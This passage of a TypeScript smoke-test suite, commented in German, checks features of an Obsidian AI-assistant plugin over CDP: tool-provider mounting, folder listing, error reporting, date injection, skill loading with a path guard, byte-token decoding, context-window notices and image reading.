        const r = await pollUntil<{ chips: string[]; queries: string[] }>(cdp, `
          const view = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view;
          const chips = [...view.containerEl.querySelectorAll(".koda-ctx-chip")].map((c) => c.getAttribute("title"));
          const queries = (window.__kodaRagSeen || []).filter((s) => s.op === "search").map((s) => s.q);
          return chips.includes("Notes/Compaction.md") ? { chips, queries } : null;
        `, 5_000);
        // Der Chat muss im Kontext-Tab WEG sein (display none) — sonst steht das Kontext-Panel
        // zwar im DOM, aber 800 px unterhalb des Sichtbaren (Spezifitaets-Fehler in styles.css,
        // gemessen 2026-09-25; DOM-Existenz der Chips allein hatte ihn nie gefangen).
        const chatWeg = await cdp.evaluate<boolean>(`
          const view = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view;
          const chat = view.containerEl.querySelector('.okit-hub-panel[data-tab="chat"]');
          const kontext = view.containerEl.querySelector(".koda-ctx-body");
          return chat !== null && getComputedStyle(chat).display === "none" && kontext !== null && kontext.getBoundingClientRect().top < window.innerHeight;
        `);
        ok46 = r !== null && r.queries.includes("Welche Werkzeuge hat Koda?") && chatWeg;
        detail46 = r === null
          ? "kein Vault-Chip binnen 5 s nach dem Tippen"
          : `Chips ${r.chips.join(", ")} · Suchen ${r.queries.map((q) => `„${q}"`).join(", ")} · Chat im Kontext-Tab ausgeblendet und Panel im Bild: ${String(chatWeg)}`;
      } catch (error) {
        detail46 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const view = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view;
          const input = view.containerEl.querySelector("textarea.koda-input");
          if (input) input.value = "";
          p.setContextQuery("");
          p.setContextMode("workspace");
          view.setTab("chat");
          return true;
        `).catch(() => undefined);
        await removeRagStub();
      }
      record("46. Kontext-Tab: Vault-Vorschau folgt dem Entwurf im Eingabefeld (entprellt)", ok46, detail46);
    }

    // --- 47. Werkzeug-Anbieter: ein fremdes Plugin wird montiert, geroutet, abgeschaltet, entfernt ---
    // Spike 2026-09-25 (Cockpit-Task „Werkzeug-Anbieter-Vertrag"). Die pure Schicht ist
    // unit-getestet; hier zaehlt die NAHT: liest `currentToolNames()` wirklich aus
    // `app.plugins.plugins[*].api`, geht `buildTools().run()` an `executeTool()` des Anbieters,
    // greift der Nutzer-Schalter aus `toolsDisabled` auch fuer ein montiertes Werkzeug, und
    // verschwindet das Werkzeug samt Route, sobald der Anbieter weg ist? Ein Stub unter einer
    // eigenen Plugin-Id — kein echtes Plugin traegt sie, also kann der Punkt nichts
    // ueberschreiben (CORE-TEST-21). Stub-Form = Vertragsstand vault-rag 92c6c4d.
    const PROV = "koda-smoke-provider";
    let detail47 = "nicht gelaufen";
    let ok47 = false;
    const provVorher = await cdp.evaluate<boolean>(`return !!app.plugins.plugins[${JSON.stringify(PROV)}];`);
    if (provVorher) {
      detail47 = `uebersprungen — ${PROV} existiert bereits (Rest eines abgebrochenen Laufs)`;
      record("47. Werkzeug-Anbieter: montiert, geroutet, abschaltbar, entfernt", true, detail47);
    } else {
      try {
        const vorher = await cdp.evaluate<string[]>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].currentToolNames();`);
        await cdp.evaluate(`
          window.__kodaProvCalls = [];
          app.plugins.plugins[${JSON.stringify(PROV)}] = {
            api: {
              version: 1,
              tools: (opts) => [
                { name: "smoke_echo", description: "Smoke: " + String(opts && opts.lang), parameters: { type: "object", properties: { text: { type: "string", description: "x" } }, required: ["text"] }, writes: false },
                { name: "read_note", description: "Kollision mit dem Wirt — darf NICHT montiert werden", parameters: { type: "object", properties: {}, required: [] }, writes: false },
                { name: "related_notes", description: "Anbieter-Fassung", parameters: { type: "object", properties: { path: { type: "string", description: "p" } }, required: ["path"] }, writes: false },
              ],
              executeTool: async (name, args, opts) => {
                window.__kodaProvCalls.push({ name, args, lang: opts && opts.lang, hatConfirm: typeof (opts && opts.confirm) === "function" });
                return { ok: true, content: name === "related_notes" ? "related:" + String(args.path) : "echo:" + String(args.text) };
              },
            },
          };
          return true;
        `);
        const p = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const mit = await cdp.evaluate<string[]>(`return ${p}.currentToolNames();`);
        const defs = await cdp.evaluate<{ name: string; description: string }[]>(`return ${p}.currentToolDefs().filter(d => d.name === "smoke_echo" || d.name === "read_note");`);
        const lauf = await cdp.evaluate<{ ok: boolean; content?: string; error?: string }>(`return await ${p}.buildTools().run("smoke_echo", { text: "hallo" });`);
        // Wirts-Name aus dem Anbieter: `related_notes` muss an den Anbieter gehen, nicht in
        // Kodas eigenen Pfad (Praxistest-Befund 2026-09-25: die erste Fassung routete nach Name).
        const related = await cdp.evaluate<{ ok: boolean; content?: string; error?: string }>(`return await ${p}.buildTools().run("related_notes", { path: "Notes/Tools.md" });`);
        const calls = await cdp.evaluate<{ name: string; args: unknown; lang: string; hatConfirm: boolean }[]>(`return window.__kodaProvCalls;`);
        // Nutzer-Schalter: abgeschaltet heisst nicht gesendet UND nicht ausfuehrbar.
        const aus = await cdp.evaluate<{ names: string[]; lauf: { ok: boolean; error?: string } }>(`
          const p = ${p};
          const alt = p.settings.toolsDisabled;
          p.settings.toolsDisabled = [...alt, "smoke_echo"];
          const names = p.currentToolNames();
          const lauf = await p.buildTools().run("smoke_echo", { text: "x" });
          p.settings.toolsDisabled = alt;
          return { names, lauf };
        `);
        // Anbieter weg: Werkzeug weg, Aufruf meldet Klartext statt zu werfen.
        const weg = await cdp.evaluate<{ names: string[]; lauf: { ok: boolean; error?: string } }>(`
          delete app.plugins.plugins[${JSON.stringify(PROV)}];
          const p = ${p};
          return { names: p.currentToolNames(), lauf: await p.buildTools().run("smoke_echo", { text: "x" }) };
        `);
        const readNoteDef = defs.find((d) => d.name === "read_note");
        ok47 = !vorher.includes("smoke_echo")
          && mit.includes("smoke_echo")
          && mit.filter((n) => n === "read_note").length === 1
          && readNoteDef !== undefined && !readNoteDef.description.startsWith("Kollision")
          && lauf.ok === true && lauf.content === "echo:hallo"
          && related.ok === true && related.content === "related:Notes/Tools.md"
          && calls.length === 2 && calls[0]!.name === "smoke_echo" && (calls[0]!.lang === "de" || calls[0]!.lang === "en") && calls[0]!.hatConfirm
          && calls[1]!.name === "related_notes"
          && !aus.names.includes("smoke_echo") && aus.lauf.ok === false && /abgeschaltet/.test(aus.lauf.error ?? "")
          && !weg.names.includes("smoke_echo") && weg.lauf.ok === false && /nicht mehr verf/.test(weg.lauf.error ?? "");
        detail47 = `vorher ${vorher.length} Werkzeuge · mit Anbieter ${mit.length} (smoke_echo ${mit.includes("smoke_echo") ? "montiert" : "FEHLT"}, read_note ${mit.filter((n) => n === "read_note").length}× — ${readNoteDef?.description.startsWith("Kollision") ? "ANBIETER GEWANN" : "Wirt gewann"}) · `
          + `run → ${lauf.ok ? `„${lauf.content}“` : `Fehler „${lauf.error}“`} · related_notes → ${related.ok ? `„${related.content}“` : `Fehler „${related.error}“`} · executeTool sah lang=${calls[0]?.lang}, confirm=${calls[0]?.hatConfirm} · `
          + `abgeschaltet: gesendet ${aus.names.includes("smoke_echo")}, run „${aus.lauf.error ?? "ok?!"}“ · `
          + `entfernt: gesendet ${weg.names.includes("smoke_echo")}, run „${weg.lauf.error ?? "ok?!"}“`;
      } catch (error) {
        detail47 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await cdp.evaluate(`
          delete app.plugins.plugins[${JSON.stringify(PROV)}];
          delete window.__kodaProvCalls;
          return true;
        `).catch(() => undefined);
      }
      record("47. Werkzeug-Anbieter: montiert, geroutet, abschaltbar, entfernt", ok47, detail47);
    }

    // --- 48. list_notes mit depth zeigt den Ordnerbaum — auch einen leeren Ordner auf Ebene 2 ---
    // Anlass 2026-09-26: Koda fragte nach einer Landkarte des Vaults. Die pure Schicht ist
    // unit-getestet (Kappung nach Ebenen, Reihenfolge, Warnung); offen ist hier die NAHT:
    // liefert `vault.getAllFolders()` einen Ordner ohne Notiz auch in der ZWEITEN Ebene, und
    // kommt `depth` als String aus dem Modell ueber `run()` im Baum an? Gebaut wird zwei Projekte
    // — eines mit `_Tasks` UND leerem `_Meilensteine`, eines nur mit `_Tasks` —, also genau die
    // Frage „fehlt irgendwo ein Struktur-Ordner?". Eigenen Zustand vorher pruefen (CORE-TEST-21).
    const W48 = "Koda/smoke48";
    let detail48 = "nicht gelaufen";
    let ok48 = false;
    let eigen48 = true;
    try {
      const r48 = await cdp.evaluate<{
        vorher: boolean;
        tief?: { ok: boolean; content?: string; error?: string };
        flach?: { ok: boolean; content?: string; error?: string };
      }>(`
        const W = ${JSON.stringify(W48)};
        if (app.vault.getAbstractFileByPath(W) !== null) return { vorher: true };
        await app.vault.createFolder(W + "/A/_Tasks");
        await app.vault.createFolder(W + "/A/_Meilensteine");
        await app.vault.createFolder(W + "/B/_Tasks");
        await app.vault.create(W + "/A/_Tasks/t.md", "x");
        await app.vault.create(W + "/B/_Tasks/u.md", "x");
        const t = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools();
        return {
          vorher: false,
          tief: await t.run("list_notes", { folder: W, depth: "2" }),
          flach: await t.run("list_notes", { folder: W }),
        };
      `);
      eigen48 = !r48.vorher;
      if (r48.vorher) {
        detail48 = `${W48} existiert schon (Rest eines abgebrochenen Laufs?) — nicht gemessen, bitte von Hand entfernen`;
      } else {
        const tief = r48.tief?.content ?? r48.tief?.error ?? "";
        const flach = r48.flach?.content ?? r48.flach?.error ?? "";
        const kopf = /Ordnerbaum bis Tiefe 2 \(5 Ordner/.test(tief);
        const leer = tief.includes(`  ${W48}/A/_Meilensteine/ (keine Notiz)`);
        const tasksB = tief.includes(`  ${W48}/B/_Tasks/ (1 Notiz)`);
        // Die flache Liste bleibt, wie sie war — depth darf das Verhalten ohne Parameter nicht aendern.
        const flachWieVorher = flach.includes("Unterordner: ") && !flach.includes("Ordnerbaum");
        ok48 = r48.tief?.ok === true && kopf && leer && tasksB && flachWieVorher;
        detail48 = `Kopf ${kopf ? "„Tiefe 2, 5 Ordner“" : `FALSCH: ${tief.split("\n").slice(0, 2).join(" ⏎ ").slice(0, 90)}`} · `
          + `leeres _Meilensteine ${leer ? "gesehen" : "FEHLT"} · B/_Tasks ${tasksB ? "gesehen" : "FEHLT"} · `
          + `ohne depth ${flachWieVorher ? "unverändert flach" : "VERÄNDERT"}`;
      }
    } catch (error) {
      detail48 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      if (eigen48) await cdp.evaluate(`
        const f = app.vault.getAbstractFileByPath(${JSON.stringify(W48)});
        if (f) await app.vault.delete(f, true);
        return true;
      `).catch(() => undefined);
    }
    record("48. list_notes mit depth zeigt den Ordnerbaum, leere Ordner der zweiten Ebene inklusive", ok48, detail48);

    // --- 50. Kit-Chat-Client (Welle 11): HTTP 200 mit JSON-Fehlerkoerper wird als Fehler
    // gemeldet, mit der Servermeldung ----------------------------------------------------
    // Der alte Client las den Koerper als SSE, fand keine `data:`-Zeile und lieferte eine
    // LEERE Erfolgsantwort — der Nutzer sah eine leere Blase ohne Grund. Der Kit-Client
    // (`createChatClient`) prueft den Koerper und meldet `http` mit der Servermeldung. Wie
    // Punkt 40 ein echter p.ask()-Roundtrip aus dem Renderer (XHR-Transport) gegen einen
    // eigenen Server — die Obsidian-Kante (main.ts setzt lastNotice, view.ts rendert) ist
    // durch Unit-Tests nicht zu sehen.
    const errStub = { content: "", finishReason: "stop", errorBody: JSON.stringify({ error: { message: "model not loaded" } }) };
    const fake50 = await startFakeEndpoint(0, errStub);
    let detail50 = "";
    let ok50 = false;
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.endpoints = [{ url: ${JSON.stringify(fake50.url)} }];
        await p.saveSettings();
        await p.newChat();
        void p.ask("Smoke-Test: bitte antworten.");
        return true;
      `);
      const getroffen50 = await pollUntil<{ noticeText: string; noticeKlasse: string; busy: boolean }>(
        cdp,
        `
          const p2 = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          if (p2.busy) return null;
          const el = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0]?.view?.containerEl;
          // Ein Anfragefehler steht als ".koda-msg.koda-error" im Verlauf (view.ts), nicht als Notiz.
          const notice = el?.querySelector(".koda-msg.koda-error");
          if (!notice) return null;
          return { noticeText: notice.textContent.trim(), noticeKlasse: notice.className, busy: p2.busy };
        `,
        15_000,
      );
      ok50 =
        getroffen50 !== null
        && getroffen50.busy === false
        && getroffen50.noticeKlasse.includes("koda-error")
        && getroffen50.noticeText.includes("model not loaded");
      detail50 = getroffen50
        ? `Notiz „${getroffen50.noticeText.slice(0, 120)}“ (${getroffen50.noticeKlasse})`
        : "kein Fehlerhinweis innerhalb 15s (leere Antwort ohne Grund?)";
    } catch (error) {
      detail50 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await fake50.close();
    }
    record("50. HTTP 200 mit JSON-Fehlerkörper meldet die Servermeldung statt einer leeren Antwort (Kit-Chat-Client)", ok50, detail50);

    // --- 51. Datum und Uhrzeit (Welle 14): `## Now` im Prompt, `get_datetime` als Werkzeug ---
    // Die pure Schicht ist unit-getestet (Format, Zeitzone, Hash-Stabilitaet). Offen ist die NAHT:
    // kommt der Anhang ueber `previewSystemPrompt()` im echten Host an — Zeitzone aus dem Renderer,
    // `realClock` aus dem vendorten Kit —, steht das Werkzeug in der gesendeten Liste, und nennen
    // beide dasselbe Datum wie die Uhr des Renderers? Die Gegenprobe ist der Kalendertag selbst:
    // `new Date()` im Renderer, lokal formatiert, nicht ein zweites Mal durch renderNow gerechnet.
    let detail49 = "nicht gelaufen";
    let ok49 = false;
    try {
      const r49 = await cdp.evaluate<{
        inListe: boolean;
        lauf: { ok: boolean; content?: string; error?: string };
        prompt: string;
        heute: string;
      }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const d = new Date();
        const pad = (n) => String(n).padStart(2, "0");
        return {
          inListe: p.currentToolNames().includes("get_datetime"),
          lauf: await p.buildTools().run("get_datetime", {}),
          prompt: await p.previewSystemPrompt(),
          heute: d.getFullYear() + "-" + pad(d.getMonth() + 1) + "-" + pad(d.getDate()),
        };
      `);
      const FORM = /^(\d{4}-\d{2}-\d{2}) \((Monday|Tuesday|Wednesday|Thursday|Friday|Saturday|Sunday)\) \d{2}:\d{2}, \S+$/;
      const zeile = r49.lauf.content ?? "";
      const nowAnhang = r49.prompt.split("\n## Now\n")[1]?.split("\n")[0] ?? "";
      const datumLauf = FORM.exec(zeile)?.[1];
      const datumPrompt = FORM.exec(nowAnhang)?.[1];
      ok49 = r49.inListe && r49.lauf.ok === true && datumLauf === r49.heute && datumPrompt === r49.heute
        && r49.prompt.trimEnd().endsWith(nowAnhang);
      detail49 = `Werkzeug in der Liste: ${r49.inListe} · get_datetime → ${r49.lauf.ok ? `„${zeile}“` : `Fehler „${r49.lauf.error}“`} · `
        + `## Now im Prompt: ${nowAnhang !== "" ? `„${nowAnhang}“` : "FEHLT"}${r49.prompt.trimEnd().endsWith(nowAnhang) ? " (letzter Abschnitt)" : " (NICHT am Ende)"} · `
        + `Kalendertag der Renderer-Uhr ${r49.heute}${datumLauf === r49.heute && datumPrompt === r49.heute ? " stimmt" : " WEICHT AB"}`;
    } catch (error) {
      detail49 = `Abbruch: ${errorMessage(error)}`;
    }
    record("51. Datum und Uhrzeit: ## Now im Prompt und get_datetime nennen den Kalendertag der Renderer-Uhr", ok49, detail49);

    // --- 52. Zweistufiges Skill-Laden (Welle 14): pinned voll, der Rest auf Abruf via load_skill ---
    // Zwei echte Dateien unter `<Koda>/Skills/`: eine gepinnt, eine nicht. Gemessen wird ueber den
    // echten Weg — `readSkills()` liest den Vault, `previewSystemPrompt()` baut den Prompt,
    // `run("load_skill")` liest die Datei. Der Pfad-Guard wird an der Naht geprueft: ein Name mit
    // Pfad darf keine Notiz ausserhalb von `Skills/` liefern. Eigenen Zustand vorher pruefen.
    const S51 = ["Koda/Skills/smoke51-pin.md", "Koda/Skills/smoke51-lazy.md", "Koda/smoke51-ausserhalb.md"];
    let detail51 = "nicht gelaufen";
    let ok51 = false;
    let eigen51 = true;
    try {
      const r51 = await cdp.evaluate<{
        vorher: boolean;
        prompt?: string;
        status?: string | null;
        lazy?: { ok: boolean; content?: string; error?: string };
        pin?: { ok: boolean; content?: string; error?: string };
        pfad?: { ok: boolean; content?: string; error?: string };
        fremd?: { ok: boolean; content?: string; error?: string };
        unbekannt?: { ok: boolean; content?: string; error?: string };
      }>(`
        const P = ${JSON.stringify(S51)};
        for (const f of P) if (app.vault.getAbstractFileByPath(f) !== null) return { vorher: true };
        await app.vault.create(P[0], "---\\ndescription: smoke pin\\npinned: true\\n---\\nPIN-BODY-51");
        await app.vault.create(P[1], "---\\ndescription: smoke lazy\\n---\\nLAZY-BODY-51");
        await app.vault.create(P[2], "---\\ndescription: d\\n---\\nAUSSERHALB-51");
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const t = p.buildTools();
        const { selection, failed } = await p.readSkills();
        return {
          vorher: false,
          prompt: await p.previewSystemPrompt(),
          status: p.skillStatusText(selection, failed),
          lazy: await t.run("load_skill", { name: "smoke51-lazy" }),
          pin: await t.run("load_skill", { name: "smoke51-pin.md" }),
          pfad: await t.run("load_skill", { name: "../smoke51-ausserhalb" }),
          fremd: await t.run("load_skill", { name: "Koda/smoke51-ausserhalb" }),
          unbekannt: await t.run("load_skill", { name: "gibt-es-nicht" }),
        };
      `);
      eigen51 = !r51.vorher;
      if (r51.vorher) {
        detail51 = "smoke51-Dateien existieren schon (Rest eines abgebrochenen Laufs?) — nicht gemessen, bitte von Hand entfernen";
      } else {
        const pr = r51.prompt ?? "";
        const pinVoll = pr.includes("PIN-BODY-51");
        const lazyNurKopf = pr.includes("smoke lazy") && !pr.includes("LAZY-BODY-51") && pr.includes("call load_skill");
        const geholt = r51.lazy?.ok === true && (r51.lazy.content ?? "").includes("LAZY-BODY-51");
        const idem = r51.pin?.ok === true && (r51.pin.content ?? "").includes("PIN-BODY-51");
        const guard = r51.pfad?.ok === false && r51.fremd?.ok === false
          && !(r51.pfad?.error ?? "").includes("AUSSERHALB") && !(r51.fremd?.error ?? "").includes("AUSSERHALB");
        const liste = r51.unbekannt?.ok === false && /smoke51-lazy/.test(r51.unbekannt.error ?? "") && /smoke51-pin/.test(r51.unbekannt.error ?? "");
        const meldung = /on demand|auf Abruf/.test(r51.status ?? "");
        ok51 = pinVoll && lazyNurKopf && geholt && idem && guard && liste && meldung;
        detail51 = `gepinnt: Body im Prompt ${pinVoll} · ungepinnt: nur Beschreibung + Hinweis ${lazyNurKopf} · load_skill holt den Body ${geholt} · gepinnter Skill idempotent ${idem} · `
          + `Pfad-Guard (../ und Ordner/Name) ${guard ? "lehnt ab" : "LIEFERT FREMDE NOTIZ"} · unbekannter Name nennt die Liste ${liste} · Ladezustand „${(r51.status ?? "").split("\n").find((z) => /on demand|auf Abruf/.test(z)) ?? "FEHLT"}“`;
      }
    } catch (error) {
      detail51 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      if (eigen51) await cdp.evaluate(`
        for (const f of ${JSON.stringify(S51)}) { const x = app.vault.getAbstractFileByPath(f); if (x) await app.vault.delete(x, true); }
        return true;
      `).catch(() => undefined);
    }
    record("52. Skills laden zweistufig: pinned voll, der Rest nur als Beschreibung, load_skill holt den Body und hält den Pfad-Guard", ok51, detail51);

    // --- 53. Byte-Token-Guard (Welle 14): literale <0x..>-Folgen werden VOR dem Schreiben dekodiert ---
    // Belege aus dem Vault Arbeit (koda-start.md, koda-dashboard.md). Gemessen wird der echte
    // Schreibweg ueber `run("write_note")` in den Koda-Ordner (frei, ohne Dialog): was in der Datei
    // landet, nicht was das Werkzeug meldet. Die unvollstaendige Folge darf KEINE Datei erzeugen.
    const W52 = "Koda/smoke52.md";
    const W52b = "Koda/smoke52-kaputt.md";
    let detail52 = "nicht gelaufen";
    let ok52 = false;
    let eigen52 = true;
    try {
      const r52 = await cdp.evaluate<{
        vorher: boolean;
        gut?: { ok: boolean; error?: string };
        text?: string | null;
        kaputt?: { ok: boolean; error?: string };
        kaputtDa?: boolean;
        ascii?: string | null;
      }>(`
        const a = ${JSON.stringify(W52)}, b = ${JSON.stringify(W52b)};
        if (app.vault.getAbstractFileByPath(a) !== null || app.vault.getAbstractFileByPath(b) !== null) return { vorher: true };
        const t = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools();
        const gut = await t.run("write_note", { path: a, content: "Ordner <0xF0><0x9F><0x97><0x82> und Koda<0xE2><0x80><0xAF>Dashboard, Hex <0x0A> bleibt", mode: "create" });
        const f = app.vault.getAbstractFileByPath(a);
        const text = f ? await app.vault.read(f) : null;
        const kaputt = await t.run("write_note", { path: b, content: "abgeschnitten <0xF0><0x9F> hier", mode: "create" });
        return { vorher: false, gut, text, kaputt, kaputtDa: app.vault.getAbstractFileByPath(b) !== null };
      `);
      eigen52 = !r52.vorher;
      if (r52.vorher) {
        detail52 = "smoke52-Dateien existieren schon (Rest eines abgebrochenen Laufs?) — nicht gemessen, bitte von Hand entfernen";
      } else {
        // Die Schreibwerkzeuge ersetzen schmale Leerzeichen (hier U+202F aus den Byte-Token) seit dem Kit durch gewöhnliche (54a387e5b).
        const soll = "Ordner \u{1F5C2} und Koda Dashboard, Hex <0x0A> bleibt";
        const dekodiert = r52.text === soll;
        const abgelehnt = r52.kaputt?.ok === false && r52.kaputtDa === false && /<0xF0><0x9F>/.test(r52.kaputt.error ?? "");
        ok52 = r52.gut?.ok === true && dekodiert && abgelehnt;
        detail52 = `Datei enthält ${dekodiert ? "🗂, U+202F als Leerzeichen und das literale <0x0A>" : `FALSCH: ${JSON.stringify(r52.text)}`} · `
          + `unvollständige Folge ${abgelehnt ? "abgelehnt, keine Datei" : `NICHT abgelehnt (ok=${r52.kaputt?.ok}, Datei da=${r52.kaputtDa})`}`;
      }
    } catch (error) {
      detail52 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      if (eigen52) await cdp.evaluate(`
        for (const f of ${JSON.stringify([W52, W52b])}) { const x = app.vault.getAbstractFileByPath(f); if (x) await app.vault.delete(x, true); }
        return true;
      `).catch(() => undefined);
    }
    record("53. Byte-Token-Guard: <0xF0><0x9F><0x97><0x82> landet als 🗂 in der Datei, eine abgeschnittene Folge wird abgelehnt", ok52, detail52);

    // --- 54. Kontextfenster-Hinweis (Welle 14): Notice mit „Uebernehmen", Koda ueberschreibt nichts ---
    // Der Teil, den kein Unit-Test sieht: `createFragment` im echten Renderer, die Notice im DOM und
    // der Klick, der die Einstellung schreibt. Ein eindeutiger Modellname (Schluessel der
    // Einmal-Pruefung) und ein ersetztes `probeContext` halten das Netz heraus. Die Einstellung
    // wird vorher gemerkt und im `finally` zurueckgesetzt.
    let detail53 = "nicht gelaufen";
    let ok53 = false;
    const vorher53 = await cdp.evaluate<number>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.contextWindowTokens;`);
    try {
      const r53 = await cdp.evaluate<{
        vorBesitz: number;
        nachWarnung: number;
        text: string;
        knopf: string;
        nachKlick: number;
        bestaetigung: boolean;
        nochmal: number;
      }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        ${attrappe("probeContext", "async () => null")}
        p.settings.contextWindowTokens = 260000;
        const sichtbar = () => [...document.querySelectorAll(".notice")];
        const ep = { url: "http://127.0.0.1:1/smoke53", apiKey: "" };
        await p.checkContextWindow(ep, "smoke53", "smoke53-ctx64k");
        const warn = sichtbar().find((n) => n.textContent.includes("65536"));
        const text = warn ? warn.textContent : "";
        const btn = warn ? warn.querySelector("button") : null;
        const knopf = btn ? btn.textContent : "";
        const nachWarnung = p.settings.contextWindowTokens;
        if (btn) btn.click();
        await new Promise((r) => setTimeout(r, 200));
        const nachKlick = p.settings.contextWindowTokens;
        const bestaetigung = sichtbar().some((n) => n.textContent.includes("65536") && !n.querySelector("button"));
        const vorAnzahl = sichtbar().length;
        await p.checkContextWindow(ep, "smoke53", "smoke53-ctx64k");
        return { vorBesitz: 260000, nachWarnung, text, knopf, nachKlick, bestaetigung, nochmal: sichtbar().length - vorAnzahl };
      `);
      ok53 = r53.text.includes("65536") && r53.text.includes("260000") && r53.nachWarnung === 260000 && r53.knopf === "" && r53.nochmal === 0;
      detail53 = `Notice „${r53.text.slice(0, 80)}…“ · Knopf „${r53.knopf}“ (soll keiner) · Einstellung danach ${r53.nachWarnung} (soll 260000) · zweiter Aufruf ${r53.nochmal === 0 ? "schweigt" : `MELDET ERNEUT (${r53.nochmal})`}`;
    } catch (error) {
      detail53 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        ${raeumeAttrappe("probeContext")}
        p.settings.contextWindowTokens = ${JSON.stringify(vorher53)};
        await p.saveSettings();
        return true;
      `).catch(() => undefined);
      await clearNotices(cdp).catch(() => undefined);
    }
    record("54. Kontextfenster-Hinweis: kleineres geladenes Fenster gilt von selbst, Notice ohne Knopf, Einstellung bleibt, zweiter Aufruf schweigt", ok53, detail53);

    // --- 55–58. Bilder ansehen und erzeugen (Welle 14) ---------------------------------------
    // Gemessen wird die Naht zum Host: Bild aus dem Vault lesen, als Data-URL in den Request
    // bringen, Plugin-Register der Anbieter. Modell und Anbieter sind Stubs — die Stubs tragen
    // die ID des ECHTEN Besitzers (`image-to-markdown`, `local-image-generator`), weil Koda nur
    // dort liest; existiert dort schon ein Eintrag, uebersprungen wie bei Punkt 43.
    const PNG_B64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
    const BILD = "Koda/smoke55.png";
    const setzeModell = (model: string, url: string): Promise<unknown> => cdp.evaluate(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${JSON.stringify(url)}, model: ${JSON.stringify(model)} }];
      await p.saveSettings();
      await p.newChat();
      return true;
    `);
    const legeBildAn = (): Promise<unknown> => cdp.evaluate(`
      if (!app.vault.getFolderByPath("Koda")) await app.vault.createFolder("Koda");
      const alt = app.vault.getFileByPath(${JSON.stringify(BILD)});
      if (alt) await app.vault.delete(alt);
      const bin = atob(${JSON.stringify(PNG_B64)});
      const bytes = new Uint8Array(bin.length);
      for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
      await app.vault.createBinary(${JSON.stringify(BILD)}, bytes.buffer);
      return true;
    `);
    const raeumeBildAuf = (): Promise<unknown> => cdp.evaluate(`
      const f = app.vault.getFileByPath(${JSON.stringify(BILD)});
      if (f) await app.vault.delete(f);
      return true;
    `).catch(() => undefined);
    const frageUndWarte = async (frage: string, fake: { bodies: unknown[] }, anzahl: number): Promise<void> => {
      await cdp.evaluate(`void app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].ask(${JSON.stringify(frage)}); return true;`);
      await pollUntil<boolean>(cdp, `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].busy ? null : true;`, 20_000);
      for (let i = 0; i < 40 && fake.bodies.length < anzahl; i++) await new Promise((r) => setTimeout(r, 250));
    };
    type Wire = { role: string; content: unknown };
    const toolNachricht = (b: { messages: Wire[] }): Wire | undefined => b.messages.find((m) => m.role === "tool");
    const installOcrStub = (text: string): Promise<unknown> => cdp.evaluate(`
      window.__kodaOcrSeen = [];
      app.plugins.plugins["image-to-markdown"] = { __kodaSmokeStub: true, api: { version: 1, extractText: async (p) => { window.__kodaOcrSeen.push(p); return ${JSON.stringify(text)}; } } };
      return true;
    `);
    const removeOcrStub = (): Promise<unknown> => cdp.evaluate(`
      if (app.plugins.plugins["image-to-markdown"]?.__kodaSmokeStub) delete app.plugins.plugins["image-to-markdown"];
      delete window.__kodaOcrSeen;
      return true;
    `).catch(() => undefined);
    const ocrVorher = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["image-to-markdown"];`);
    const genVorher = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["local-image-generator"];`);

    try {
      // ── 55: Vision-Kette — das Bild kommt als image_url-Part im Tool-Ergebnis an ──
      let ok55 = false; let detail55 = "nicht gelaufen";
      const fake55 = await startScriptedEndpoint((_b, n) => n === 1
        ? { toolCall: { name: "read_image", args: JSON.stringify({ path: BILD }) } }
        : { content: "Ich sehe ein rotes Pixel." });
      try {
        await legeBildAn();
        await setzeModell("google/gemma-4-e4b", fake55.url);
        await frageUndWarte("Was zeigt " + BILD + "?", fake55, 2);
        const b1 = fake55.bodies[0]; const b2 = fake55.bodies[1];
        const angeboten = b1?.tools?.some((t) => t.function.name === "read_image") === true;
        const tn = b2 === undefined ? undefined : toolNachricht(b2);
        const parts = Array.isArray(tn?.content) ? (tn.content as { type: string; image_url?: { url: string } }[]) : [];
        const url = parts.find((x) => x.type === "image_url")?.image_url?.url ?? "";
        const log = await cdp.evaluate<{ images: unknown; base64: boolean }>(`
          const log = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].chatLog;
          return { images: log.find((m) => m.role === "tool")?.images ?? null, base64: JSON.stringify(log).includes("base64") };
        `);
        ok55 = angeboten && url === `data:image/png;base64,${PNG_B64}` && parts[0]?.type === "text"
          && JSON.stringify(log.images) === JSON.stringify([{ path: BILD }]) && !log.base64;
